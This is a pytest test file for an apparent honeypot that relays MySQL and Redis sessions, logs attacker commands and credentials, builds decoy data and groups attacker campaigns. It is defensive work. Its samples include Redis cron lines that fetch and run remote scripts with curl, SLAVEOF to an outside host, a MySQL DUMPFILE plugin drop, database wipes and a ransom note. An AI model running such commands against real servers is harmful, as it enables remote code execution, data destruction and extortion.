import asyncio
import importlib.util
import json
import random
import re
import sys
import time
from datetime import date, timedelta

import pytest

import campaigns
import file_drops
import log_parser
import lures
import persona
import relay
from company import Company
from conftest import REPO
from test_file_drops import A, B, T0, Sensor, at

WORDS = re.compile(r"melissae|honeypot|honey|decoy|bait|\btrap\b|lure|fake|sensor", re.I)
BAIT, SECRET = "svc-sync412", "Tidal2Copper3Moon"


def load(name):
    folder = REPO / "modules" / name / "relay"
    sys.path.insert(0, str(folder))
    try:
        spec = importlib.util.spec_from_file_location(f"{name}_relay", folder / "server.py")
        module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(module)
    finally:
        sys.path.remove(str(folder))
    return module


mysql, redis = load("mysql"), load("redis")
site_data = sys.modules["site_data"]


class Journal:
    def __init__(self):
        self.events = []

    def write(self, event):
        self.events.append({k: v for k, v in event.items() if k not in ("ts", "ip", "port") and v is not None})


# A visitor, the relay and a server that plays the given part
def play(tmp_path, session, server, visitor, **options):
    journal, seen = Journal(), bytearray()

    async def main():
        async def real(reader, writer):
            assert (await reader.readexactly(28))[:12] == relay.PROXY_SIGNATURE
            await server(reader, writer, seen)
            writer.close()

        behind = await asyncio.start_server(real, "127.0.0.1", 0)
        middle = relay.Relay("test", 0, behind.sockets[0].getsockname()[1], session, journal, bait_user=BAIT, **options)
        middle.state = relay.State(tmp_path)

        async def welcome(reader, writer):
            try:
                peers = writer.get_extra_info("peername"), writer.get_extra_info("sockname")
                await session(middle, (reader, writer), await middle.reach(*peers)).serve()
            except (OSError, EOFError, ValueError):
                pass
            finally:
                writer.close()

        front = await asyncio.start_server(welcome, "127.0.0.1", 0)
        reader, writer = await asyncio.open_connection("127.0.0.1", front.sockets[0].getsockname()[1])
        got = await asyncio.wait_for(visitor(reader, writer), 10)
        writer.close()
        for _ in range(100):
            if journal.events and not middle.state.active:
                break
            await asyncio.sleep(0.02)
        front.close()
        behind.close()
        return got

    return asyncio.run(main()), journal.events, bytes(seen)


@pytest.mark.parametrize("step", (1, 2, 3, 7, 1000))
def test_redis_commands_are_read_whatever_the_cut(step):
    sent = (b"*3\r\n$3\r\nSET\r\n$1\r\nx\r\n$5\r\na\r\nb\0\r\nPING\r\n*0\r\n\r\nset k \"b c\"\n*1\r\n$4\r\nINFO\r\n"
            b"*2\r\n$3\r\nGET\r\n$0\r\n\r\n")
    reader = redis.Commands()
    read = [words for n in range(0, len(sent), step) for words, _ in reader.feed(sent[n:n + step])]
    assert read == [["SET", "x", "a\r\nb\0"], ["PING"], ["set", "k", "b c"], ["INFO"], ["GET", ""]]


def test_a_large_redis_value_is_not_kept():
    reader = redis.Commands()
    list(reader.feed(b"*3\r\n$3\r\nSET\r\n$1\r\nx\r\n$50000000\r\n"))
    for _ in range(50):
        assert not list(reader.feed(b"a" * 1000000))
    (words, count), = reader.feed(b"\r\n")
    assert count == 3 and len(words[2]) < 5000 and not reader.buffer
    assert list(reader.feed(b"PING\r\n")) == [(["PING"], 1)]


def test_a_cron_in_a_redis_key_stays_readable():
    assert redis.written(["set", "x", "\n\n* * * * * curl http://a/x | sh\n\n"], 3) == \
        'set x "* * * * * curl http://a/x | sh"'


async def echo(reader, writer, seen):
    while data := await reader.read(65536):
        seen.extend(data)
        writer.write(b"+OK\r\n")
        await writer.drain()


def redis_session(password=""):
    return type("S", (redis.RedisSession,), {"accounts": {BAIT: SECRET}, "password": password})


def test_redis_session(tmp_path):
    sent = f"AUTH foobared\r\nAUTH default any\r\nAUTH {BAIT} {SECRET}\r\nCONFIG GET dir\r\n".encode()

    async def visitor(reader, writer):
        writer.write(sent)
        writer.write_eof()
        return await reader.read()

    got, events, seen = play(tmp_path, redis_session(), echo, visitor)
    assert got == b"+OK\r\n" and seen == sent
    assert events == [
        {"login": False, "user": "default", "password": "foobared"},
        {"login": True, "user": "default", "password": "any"},
        {"login": True, "user": BAIT, "password": SECRET},
        {"command": "CONFIG GET dir", "user": BAIT}]
    assert not (tmp_path / "changed").exists() and (tmp_path / "visit").exists()


def test_redis_with_a_password_logs_what_it_refuses(tmp_path):
    async def visitor(reader, writer):
        writer.write(b"KEYS *\r\nAUTH right\r\nFLUSHALL\r\n")
        writer.write_eof()
        return await reader.read()

    _, events, _ = play(tmp_path, redis_session("right"), echo, visitor, record_passwords=False)
    assert events == [{"refused": "KEYS *"}, {"login": True, "user": "default"}, {"command": "FLUSHALL", "user": "default"}]
    assert (tmp_path / "changed").exists()


def test_other_protocols_on_the_redis_port(tmp_path):
    async def visitor(reader, writer):
        writer.write(b"GET / HTTP/1.1\r\nHost: a b\r\nUser-Agent: x\r\n\r\n")
        writer.write_eof()
        return await reader.read()

    assert play(tmp_path, redis_session(), echo, visitor)[1] == [{"web": "GET / HTTP/1.1"}]


def test_commands_after_a_limit_are_counted(tmp_path):
    async def visitor(reader, writer):
        writer.write(b"PING\r\n" * (relay.MAX_COMMANDS + 9))
        writer.write_eof()
        return await reader.read()

    events = play(tmp_path, redis_session(), echo, visitor)[1]
    assert len(events) == relay.MAX_COMMANDS + 1 and events[-1] == {"more": 9}


SCRAMBLE = b"abcdefghij0123456789"


def packet(order, body):
    return len(body).to_bytes(3, "little") + bytes([order]) + body


def greeting():
    flags = mysql.PROTOCOL_41 | mysql.SECURE_CONNECTION | mysql.PLUGIN_AUTH | mysql.WITH_DATABASE
    raw = flags.to_bytes(4, "little")
    return packet(0, b"\x0a8.0.46\0" + b"\1\0\0\0" + SCRAMBLE[:8] + b"\0" + raw[:2] + b"\xff\2\0" + raw[2:] + b"\x15"
                  + b"\0" * 10 + SCRAMBLE[8:] + b"\0caching_sha2_password\0")


def login(user, proof, plugin):
    flags = mysql.PROTOCOL_41 | mysql.SECURE_CONNECTION | mysql.PLUGIN_AUTH
    return packet(1, flags.to_bytes(4, "little") + b"\0" * 28 + user + b"\0" + bytes([len(proof)]) + proof
                  + plugin.encode() + b"\0")


def proof_of(plugin, password):
    make = mysql.Guesser.HASHES[plugin]
    first = make(password).digest()
    second = make(first).digest()
    mixed = make(SCRAMBLE + second if plugin == mysql.NATIVE else second + SCRAMBLE).digest()
    return mysql.mix(first, mixed)


@pytest.mark.parametrize("plugin", (mysql.NATIVE, mysql.CACHING))
@pytest.mark.parametrize("password, found", [
    (b"123456", b"123456"), (b"Root2025", b"Root2025"), (b"toor", b"toor"), (b"Xk9#unlikely", None)])
def test_password_behind_a_proof(plugin, password, found):
    guesser = mysql.Guesser(["123456", "password"])
    assert guesser.find(plugin, SCRAMBLE, proof_of(plugin, password), b"root") == found


def test_guessing_never_takes_all_the_time(monkeypatch):
    clock = [0.0]
    monkeypatch.setattr(mysql.time, "monotonic", lambda: clock[0])
    guesser, looked = mysql.Guesser(["a"]), []

    def slow(plugin, scramble, proof, prepared):
        if prepared is guesser.known[plugin]:
            looked.append(1)
            clock[0] += 1.0
    monkeypatch.setattr(guesser, "search", slow)
    for _ in range(100):
        guesser.find(mysql.NATIVE, SCRAMBLE, b"x" * 20, b"root")
    assert len(looked) <= 5
    clock[0] += 60
    guesser.find(mysql.NATIVE, SCRAMBLE, b"x" * 20, b"root")
    assert len(looked) <= 6


def mysql_session():
    return type("S", (mysql.MysqlSession,), {"accounts": {"dba": "dba123", "shop_app": "x7Kp"},
                                             "guesser": mysql.Guesser(["letmein"])})


def mysql_server(accept, error=1045):
    async def server(reader, writer, seen):
        writer.write(greeting())
        head = await reader.readexactly(4)
        await reader.readexactly(int.from_bytes(head[:3], "little"))
        writer.write(packet(2, b"\0\0\0\2\0\0\0" if accept else b"\xff" + error.to_bytes(2, "little") + b"#28000no"))
        await writer.drain()
        if accept:
            await echo(reader, writer, seen)
    return server


def query(text, order=0):
    return packet(order, b"\3" + text.encode())


@pytest.mark.parametrize("user, bait", [("dba", None), ("shop_app", BAIT)])
def test_mysql_session(tmp_path, user, bait):
    async def visitor(reader, writer):
        await reader.readuntil(b"caching_sha2_password\0")
        writer.write(login(user.encode(), proof_of(mysql.NATIVE, b"dba123"), mysql.NATIVE))
        assert (await reader.readexactly(11))[4] == 0
        writer.write(query("SHOW TABLES;") + packet(0, b"\2shop_prod") + query("/* x */ DROP DATABASE `a`"))
        writer.write(packet(1, b"rows of a local file") + b"\1\0\0\0\1")
        writer.write_eof()
        return await reader.read()

    _, events, _ = play(tmp_path, mysql_session(), mysql_server(True), visitor, lure_users=("shop_app",))
    assert events[0] == {"login": True, "user": user, "password": "dba123" if user == "dba" else "x7Kp",
                         **({"bait": bait} if bait else {})}
    assert [e["command"] for e in events[1:]] == ["SHOW TABLES", "USE shop_prod", "/* x */ DROP DATABASE `a`"]
    assert (tmp_path / "changed").exists()


def test_mysql_refusal_and_junk(tmp_path):
    async def guess(reader, writer):
        await reader.readuntil(b"caching_sha2_password\0")
        writer.write(login(b"root", proof_of(mysql.NATIVE, b"letmein"), mysql.NATIVE))
        return await reader.read()

    got, events, _ = play(tmp_path, mysql_session(), mysql_server(False), guess)
    assert got.endswith(b"no") and events == [{"login": False, "user": "root", "password": "letmein"}]

    async def leave(reader, writer):
        await reader.readuntil(b"caching_sha2_password\0")

    assert play(tmp_path, mysql_session(), mysql_server(False), leave)[1] == [{"connected": True}]


# The database may be gone, deleted by a visitor before: the password was right all the same
@pytest.mark.parametrize("error, right", [(1045, False), (1044, True), (1049, True)])
def test_mysql_login_on_a_database_that_is_gone(tmp_path, error, right):
    async def visitor(reader, writer):
        await reader.readuntil(b"caching_sha2_password\0")
        writer.write(login(b"shop_app", proof_of(mysql.NATIVE, b"letmein"), mysql.NATIVE))
        return await reader.read()

    _, events, _ = play(tmp_path, mysql_session(), mysql_server(False, error), visitor, lure_users=("shop_app",))
    assert len(events) == 1 and events[0]["login"] == right and ("bait" in events[0]) == right


@pytest.mark.parametrize("text, changes", [
    ("select 1", False), ("SHOW DATABASES", False), ("set names utf8", False), ("/* a */ select 1", False),
    ("/*!40101 SET NAMES utf8 */", True), ("insert into a values (1)", True), ("drop table a", True),
    ("select 'x' into outfile '/tmp/x'", True), ("SET GLOBAL general_log=1", True), ("select 1; drop table a", True),
    ("set @@global.general_log = @a", True), ("/* a */ select 1 /* never closed", False)])
def test_queries_that_change_something(text, changes):
    assert mysql.writes(text) == changes


# The relay and the manager read texts that attackers write: none may keep them busy
@pytest.mark.parametrize("part", ["/*", "*//*", "/*a", "/**/ ", "@@global ", ";", "; ", " ", "\n", "(", "--", "into ", "&", "curl "])
def test_no_query_keeps_the_readers_busy(part):
    text = "/*" + part * (relay.KEPT_HEAD // len(part))
    began = time.perf_counter()
    mysql.writes(text)
    action = text[:log_parser.MAX_FIELD_LEN]
    for start in ("", "a", "a "):
        campaigns.is_trivial(campaigns.normalize_command(start + action), "mysql")
        campaigns.is_trivial(action, "mysql")
        campaigns.is_exfil(start + action)
        campaigns._SEGMENT_SPLIT_RE.split(start + action)
    assert time.perf_counter() - began < 0.5


@pytest.mark.parametrize("query, trivial", [
    ("/* a */ select * from t", True), ("/**/ /* b **/show tables", True), ("/* select */ insert into t", False),
    ("/* a */*/ select * from t", False), ("insert into t values (/* a */ <n>)", False)])
def test_comments_before_a_query(query, trivial):
    assert campaigns.is_trivial(query, "mysql") == trivial


def test_the_end_of_a_long_query_is_kept():
    kept = relay.Kept()
    for part in (b"\3SELECT 0x", b"41" * 4000000, b" INTO DUMPFILE '/usr/lib/mysql/plugin/x.so'"):
        kept.add(part)
    text = mysql.statement(kept, 0)
    assert text.startswith("SELECT 0x4141") and text.endswith("INTO DUMPFILE '/usr/lib/mysql/plugin/x.so'")
    assert len(text) < 1024


def company(seed="ab12cd34", brand="Northwind Labs"):
    return Company(seed, "srv-db-01", brand, BAIT)


@pytest.mark.parametrize("stack", lures.STACKS)
def test_both_databases_tell_the_story_of_the_site(stack):
    seen = set()
    for n in range(40):
        made = company(f"seed{n:04d}")
        application = lures.random_application(random.Random(n), made.brand)
        accounts = {"root": "root", BAIT: SECRET}
        sql = site_data.make_database(made, stack, application.database, accounts,
                                      (application.user, application.password), random.Random(n))
        keys = redis.make_keys(made, stack, application.database, random.Random(n))
        stored = json.dumps(keys)
        assert f"CREATE DATABASE `{application.database}`" in sql and f"`{application.database}`.* TO '{application.user}'" in sql
        assert made.brand in sql and re.search(rf'"HSET", "{application.database}:\w+"', stored)
        cached = [row["company"] for row in made.rows["customers"] if f'\\"{row["company"]}\\"' in stored]
        assert len(cached) >= 12 and all(customer in sql for customer in cached)
        for text in (sql.replace(BAIT, ""), stored, site_data.make_settings(random.Random(n))):
            assert not WORDS.search(text)
        seen.add(sql)
    assert len(seen) == 40


def test_the_data_does_not_change_within_a_week(monkeypatch):
    def made():
        return site_data.make_database(company(), "laravel", "a", {}, ("b", "c"), random.Random(1))
    assert made() == made()
    assert company().today.weekday() == 0 and company().today <= date.today()


@pytest.mark.parametrize("kind", ("env", "mcp"))
def test_the_lure_names_the_account_that_mysql_accepts(tmp_path, kind):
    stacks = set()
    for n in range(40):
        folder = tmp_path / str(n)
        folder.mkdir()
        env, web = folder / ".env", folder / "persona" / "web"
        env.write_text(f"WEB_SITE=coming-soon\nWEB_LURE={kind}\n")
        values, _, errors = persona.ensure(env, web)
        assert not errors
        text = "".join(p.read_text() for p in web.rglob("*") if p.is_file())
        if kind == "env":
            assert all(values[key] in text for key in ("APP_DATABASE", "APP_USER", "APP_PASSWORD"))
            assert lures.read_application(text) == tuple(values[key] for key in persona.APP_KEYS)
        # A random key can hold these digits
        assert "postgres" not in text and not re.search(r"\b5432\b", text)
        assert values["APP_USER"] != values["MYSQL_USER"] and values["REDIS_PASSWORD"] == ""
        stacks.add(values["APP_STACK"])
    assert stacks == set(lures.STACKS)


def test_update_from_2_16_adopts_the_account_of_the_page(tmp_path):
    env, web = tmp_path / ".env", tmp_path / "persona" / "web"
    env.write_text("WEB_SITE=portal\nWEB_LURE=env\nWEB_BRAND=Acme Labs\n")
    persona.ensure(env, web)
    page = (web / ".env").read_bytes()
    kept = [line for line in env.read_text().splitlines()
            if not line.startswith(("APP_", "MYSQL_", "REDIS_")) and line.strip()]
    env.write_text("\n".join(kept) + "\n")
    values, drawn, errors = persona.ensure(env, web)
    assert not errors and "APP_USER" in drawn and "SHELL_USER" not in drawn
    assert (web / ".env").read_bytes() == page
    assert values["APP_USER"].encode() in page and values["APP_PASSWORD"].encode() in page
    assert persona.ensure(env, web)[1] == []


def test_rotation_changes_everything_but_the_bait(tmp_path):
    env, web = tmp_path / ".env", tmp_path / "persona" / "web"
    before = persona.ensure(env, web)[0]
    after = persona.ensure(env, web, rotate=True)[0]
    assert before["APP_PASSWORD"] != after["APP_PASSWORD"] and before["PERSONA_SEED"] != after["PERSONA_SEED"]
    assert (before["BAIT_USER"], before["BAIT_PASSWORD"]) == (after["BAIT_USER"], after["BAIT_PASSWORD"])


@pytest.mark.parametrize("line, wrong", [
    ("MYSQL_USER=a b", "MYSQL_USER"), ("MYSQL_USER=x'y", "MYSQL_USER"), ("APP_DATABASE=a;b", "APP_DATABASE"),
    ("APP_STACK=cobol", "APP_STACK"), ("REDIS_PASSWORD=a b", "REDIS_PASSWORD"), ("MYSQL_USER=root\nAPP_USER=root", "APP_USER")])
def test_values_that_would_break_a_database_are_refused(tmp_path, line, wrong):
    (tmp_path / ".env").write_text(f"{line}\nMYSQL_PASSWORD=x\n" if "MYSQL" in line else f"{line}\n")
    errors = persona.ensure(tmp_path / ".env", tmp_path / "web")[2]
    assert errors and any(error.startswith(wrong) for error in errors)


def test_bait_tried_on_a_database(tmp_path):
    for module in ("mysql", "redis"):
        log = tmp_path / module / "access.log"
        log.parent.mkdir()
        log.write_text(json.dumps({"ts": at(0), "ip": A, "port": 1, "login": False, "user": BAIT}) + "\n")
    events = log_parser.parse_all_modules(str(tmp_path), {"mysql": 1, "redis": 1}, {}, bait_user=BAIT)
    assert [(e["protocol"], e["kind"], e["bait"]) for e in events] == [("mysql", "bait", BAIT), ("redis", "bait", BAIT)]


@pytest.mark.parametrize("query, author", [
    ("SELECT 0x7f INTO DUMPFILE '/usr/lib/mysql/plugin/x.so'", A), ("select 1", None)])
def test_a_file_written_by_a_query(tmp_path, monkeypatch, query, author):
    sensor = Sensor(tmp_path)
    for n, ip in enumerate((A, B)):
        sensor.write("mysql/access.log", json.dumps({"ts": at(n), "ip": ip, "port": n + 1, "login": True, "user": "dba"}))
    sensor.write("mysql/access.log", json.dumps({"ts": at(3), "ip": A, "port": 1, "command": query, "user": "dba"}))
    sensor.drop(3, "/usr/lib/mysql/plugin/x.so", module="mysql", kind="elf-x86_64")
    real = file_drops.parse_drops
    monkeypatch.setattr(file_drops, "parse_drops", lambda *args: real(*args, now=T0 + timedelta(seconds=90)))
    events = log_parser.parse_all_modules(str(tmp_path), {"mysql": 1}, {})
    assert [(e["ip"], e["path"], e["file_type"]) for e in events if e.get("kind") == "file"] == (
        [(author, "/usr/lib/mysql/plugin/x.so", "elf-x86_64")] if author else [])


def sent(minute, ip, protocol, *actions):
    return [{"timestamp": f"2026-06-01T10:{minute:02d}:{n:02d}.000000Z", "ip": ip, "sensor_id": "s1", "protocol": protocol,
             "action": action, "kind": "command", "hash": f"{ip}{n}"} for n, action in enumerate(actions)]


OPENING = ("SET NAMES utf8mb4", "SET AUTOCOMMIT = 0", "select @@version_comment limit 1", "SHOW DATABASES", "use shop_app",
           "show tables", "SELECT * FROM customers", "SELECT * FROM `users` LIMIT 1000", "DROP DATABASE `shop_app`")
REDIS_TOUR = ("INFO", "CONFIG GET dir", "KEYS *", "GET cache:customers:1003", "FLUSHALL", "config set dir /var/spool/cron",
              "config set dbfilename root", "SAVE", "slaveof no one")


def tokens(db, events):
    db["logs"].insert_many(events)
    profiles = campaigns.collect_profiles(db, "2026-05-01T00:00:00.000000Z")
    return profiles, {ip: {kind for kind, _ in p.tokens} for ip, p in profiles.items()}


@pytest.mark.parametrize("protocol, actions", [("mysql", OPENING), ("redis", REDIS_TOUR)])
def test_the_same_client_does_not_link_two_visitors(db, protocol, actions):
    _, kinds = tokens(db, sent(0, "192.0.2.1", protocol, *actions) + sent(40, "198.51.100.7", protocol, *actions))
    assert not {"cmd", "cmdseq"} & (kinds["192.0.2.1"] | kinds["198.51.100.7"])


def test_what_an_attacker_brings_links_its_addresses(db):
    note = ("CREATE TABLE README_TO_RECOVER (id int, note text)",
            "INSERT INTO README_TO_RECOVER VALUES (1, 'write to 9f3kd82ms0qpx1@mail.example')")
    _, kinds = tokens(db, sent(0, "192.0.2.1", "mysql", *note)
                      + sent(1, "192.0.2.2", "redis", 'set x "* * * * * curl http://1.2.3.4/a.sh | sh"')
                      + sent(2, "192.0.2.3", "redis", "SLAVEOF 1.2.3.4 6379"))
    assert "cmd" in kinds["192.0.2.1"]
    assert "dl_host" in kinds["192.0.2.2"] and "dl_host" in kinds["192.0.2.3"]


@pytest.mark.parametrize("protocol, actions, title", [
    ("mysql", ["CREATE DATABASE README_TO_RECOVER"], "Database commands · create database readme_to_recover"),
    ("mysql", ["DROP DATABASE shop_app", "CREATE DATABASE README_TO_RECOVER", "use README_TO_RECOVER",
               "CREATE TABLE README (note text)", "INSERT INTO README VALUES ('write to 9f3kd82ms0qpx1@mail.example')",
               "UPDATE README SET note = 'send 0.01 BTC'"],
     "Database script · drop database, create database, use +3"),
    ("ssh", ["tar xf /opt/x9.tar"], "Shell commands · tar")])
def test_name_of_a_campaign(db, protocol, actions, title):
    profiles, _ = tokens(db, sent(0, "192.0.2.1", protocol, *actions))
    kind = "cmdseq" if len(actions) > 1 else "cmd"
    evidence = [{"kind": k, "value": v} for k, v in profiles["192.0.2.1"].tokens if k == kind]
    assert campaigns.title_text(campaigns.campaign_title(evidence, list(profiles.values()), [], [])) == title


def test_a_scan_of_open_databases_is_not_an_execution(db):
    profiles, _ = tokens(db, sent(0, "192.0.2.1", "redis", "PING", "INFO", "client list")
                         + sent(0, "192.0.2.2", "redis", "INFO", "KEYS *"))
    assert campaigns._stage([profiles["192.0.2.1"]]) == "recon"
    assert campaigns._stage([profiles["192.0.2.2"]]) == "execution"
